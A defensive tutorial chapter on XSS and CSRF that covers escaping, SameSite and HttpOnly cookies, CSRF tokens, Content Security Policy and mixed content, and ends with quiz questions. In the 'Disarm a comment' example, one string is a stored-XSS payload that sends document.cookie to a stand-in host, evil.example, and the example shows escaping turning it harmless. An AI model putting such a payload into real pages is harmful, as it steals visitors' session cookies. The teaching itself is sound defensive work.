# CSRF, XSS, and How to Stop Them
part: Browser Networking and Security
> Two attacks that every web developer must be able to explain, and the few lines that stop them. Seen through the eyes of a defender.
---
Somebody writes on the notice board of your colony: "Everyone please leave your keys under the mat. Signed, the management." It looks real, because it hangs on *your* board. That's the trick behind XSS.

## XSS
**Cross-Site Scripting** means: someone gets their JavaScript to run on **your** page. The browser can't tell that it isn't from you.

How does it get there? Through a field where users may write something, and a page that shows it without thinking.

@art wire
{"actors":[["Attacker","bad"],["Your site","server"],["Asha","browser"]],"steps":[[0,1,"comment + script","In the comment there's not only text, but also a script tag."],[1,1,"saves it","So far nothing has happened. It's just text in a database."],[2,1,"GET /comments","Asha opens the page, and hasn't done anything wrong."],[1,2,"HTML with the script","The server puts the comment into the HTML, exactly as it is."],[2,2,"runs it","For her browser, this is a script of your site. It may do everything that your own scripts may do."]]}
This kind is called stored XSS. The script waits in the database for each visitor.
@end

**The cure: text stays text.** Before output, `<` turns into `&lt;`. Then the browser shows the characters, instead of obeying them. React does this by itself:

```js
<p>{comment.text}</p>
```

Dangerous is everything that goes around it: `dangerouslySetInnerHTML`, `element.innerHTML = …`, and links that begin with `javascript:`. If users may really write HTML, clean it with a proven library such as **DOMPurify**. Never write your own filter.

## CSRF
**Cross-Site Request Forgery** is different: there's no foreign script on your page. Instead, a foreign **page** makes use of the fact that the browser sends cookies along by itself.

@art wire
{"actors":[["Asha","browser"],["Evil page","bad"],["Bank","server"]],"steps":[[0,2,"signs in, gets a cookie","An ordinary morning."],[0,1,"opens a link","Later she clicks on 'You have won!'. She's still signed in at the bank."],[1,0,"a hidden form","The page contains a form that sends itself at once, to the bank."],[0,2,"POST /transfer + cookie","Her browser sends it, and politely adds her cookie."],[2,2,"it's Asha, so OK","The bank sees a valid cookie. It can't see that Asha never wanted this."]]}
With XSS the attacker sits in your page. With CSRF they borrow your visitor's hand.
@end

::: class
XSS: someone slips a forged page into your notebook. CSRF: someone puts a form under your pen while you're signing a pile of papers.
:::

**The cure:**

1. **`SameSite=Lax`** on the cookie. Then it isn't sent along with POST requests from other websites. Modern browsers often do this already, but write it down.
2. **A CSRF token:** a secret number in each of your forms. The evil page can't read it (Same-Origin Policy!), and so can't send it.
3. **Never change anything with GET.** `GET /delete?id=7` can be set off by a simple picture.

## Secure Cookies
The four lines that belong on every login cookie:

| Setting | Stops |
|---|---|
| `HttpOnly` | A script (XSS) reading the cookie |
| `Secure` | Sending it without encryption |
| `SameSite=Lax` | CSRF |
| `Max-Age` | A stolen cookie that's valid for ever |

```text
Set-Cookie: sid=8f3a1c; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=604800
```

## Content Security Policy (CSP)
What if you still overlook something? Then a second wall helps. With the **CSP** header, you tell the browser where scripts may come from **at all**. Everything else isn't run, even if it's on the page.

@art lines
{"title":"A Content-Security-Policy","rows":[["default-src 'self'","By default only from my own origin"],["script-src 'self' https://js.razorpay.com","Scripts: mine, and those of the payment service"],["img-src 'self' data: https:","Pictures: from everywhere, as long as it's HTTPS"],["frame-ancestors 'none'","Nobody may put my page into a frame"],["object-src 'none'","No old plugins"]]}
The script from the comment stands directly in the HTML. 'self' doesn't allow that, so it stays still.
@end

Start with `Content-Security-Policy-Report-Only`. Then nothing is blocked yet, and you only see in the console what *would* be blocked.

::: mistake
Writing `script-src 'unsafe-inline'`, so that the errors go away. With that, precisely the scripts are allowed that the CSP should keep out. Use a **nonce** instead: a random word for each page view, which only your own scripts know.
:::

## Mixed Content
Your page comes over HTTPS, but loads a script over `http://`. That one can be read and changed on the way, and with it the whole page. So browsers **block** such scripts, and try to fetch pictures over HTTPS instead.

```text
Mixed Content: The page at 'https://shop.in' was loaded over HTTPS,
but requested an insecure script 'http://cdn.example/lib.js'.
```

The solution is nearly always one letter: `https://`. With the header `Strict-Transport-Security` (**HSTS**), you also tell the browser never to try your website without HTTPS again.

### Disarm a comment
A visitor writes a script into your comment field. One function turns it into harmless text:

```run
import html
comment = "Nice! <script>fetch('https://evil.example?c=' + document.cookie)</script>"
print("dangerous:", f"<p>{comment}</p>"[:60], "...")
print("safe:     ", f"<p>{html.escape(comment)}</p>"[:60], "...")
```

The browser shows `&lt;` as a `<` on the screen, but never runs it. React does this by itself with everything in curly brackets.

### A "stupid" question: who'd write JavaScript into a comment field?
Somebody who's bored, and after that everybody who finds out. React writes text safely by itself. It becomes dangerous where you switch that off, with `dangerouslySetInnerHTML`. It's called that for a reason.

## Check yourself
::: ask Does HttpOnly protect against XSS?
Only against stealing the cookie. The script still runs, and can do things in the user's name. The cure for XSS is clean output.
:::
::: ask Your API uses no cookies, but a token in the Authorization header. Is CSRF possible?
Practically not. The browser doesn't send this header by itself, so a foreign page can't do it either.
:::
::: ask What's stored XSS?
The evil script lies in your database, for example in a comment, and runs for everyone who opens the page.
:::
::: ask Why does `SameSite=Lax` stop most CSRF?
The cookie isn't sent along when a foreign page starts a POST. Without it you aren't signed in there.
:::
::: ask What does CSP do if an attacker did get a script into the page?
It allows only scripts from places on the list. The foreign one isn't run. It's the second belt, not a replacement for escaping.
:::
::: ask Interview: XSS or CSRF: explain the difference in two sentences.
With XSS foreign code runs inside your page. With CSRF no foreign code runs there, but another page uses the fact that the browser sends your cookie along.
:::
::: try Write `<b>hello</b>` into the comment field of your own project. What do you see?
If you see the characters `<b>`, all is well. If you see a **bold** hello, your page takes foreign HTML, and has to be repaired.
:::

::: remember
XSS: foreign script in your page, so treat text as text. CSRF: foreign page uses your cookie, so SameSite. CSP is the second wall.
:::
